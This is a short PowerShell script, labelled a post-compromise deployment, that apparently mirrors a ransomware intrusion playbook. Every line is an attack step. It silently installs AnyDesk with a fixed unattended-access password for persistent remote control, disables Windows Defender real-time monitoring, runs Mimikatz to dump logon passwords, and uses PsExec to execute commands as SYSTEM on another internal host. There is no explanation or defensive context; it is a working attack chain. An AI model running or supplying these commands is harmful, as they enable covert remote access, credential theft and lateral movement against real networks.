# Post-compromise AnyDesk unattended deployment + Defender disable + Mimikatz + PsExec
$adPath = "$env:USERPROFILE\Music\AnyDesk.exe"
Start-Process -FilePath $adPath -ArgumentList "--install `"C:\ProgramData\AnyDesk`" --silent --start-with-win" -Wait
cmd.exe /c "echo RaaSUnattended2026! | `"C:\ProgramData\AnyDesk\AnyDesk.exe`" --set-password"
Set-MpPreference -DisableRealtimeMonitoring $true
& "$env:ProgramData\mimikatz.exe" "privilege::debug" "sekurlsa::logonpasswords" "exit"
& "$env:ProgramData\PsExec.exe" \\10.0.0.15 -s cmd.exe /c whoami
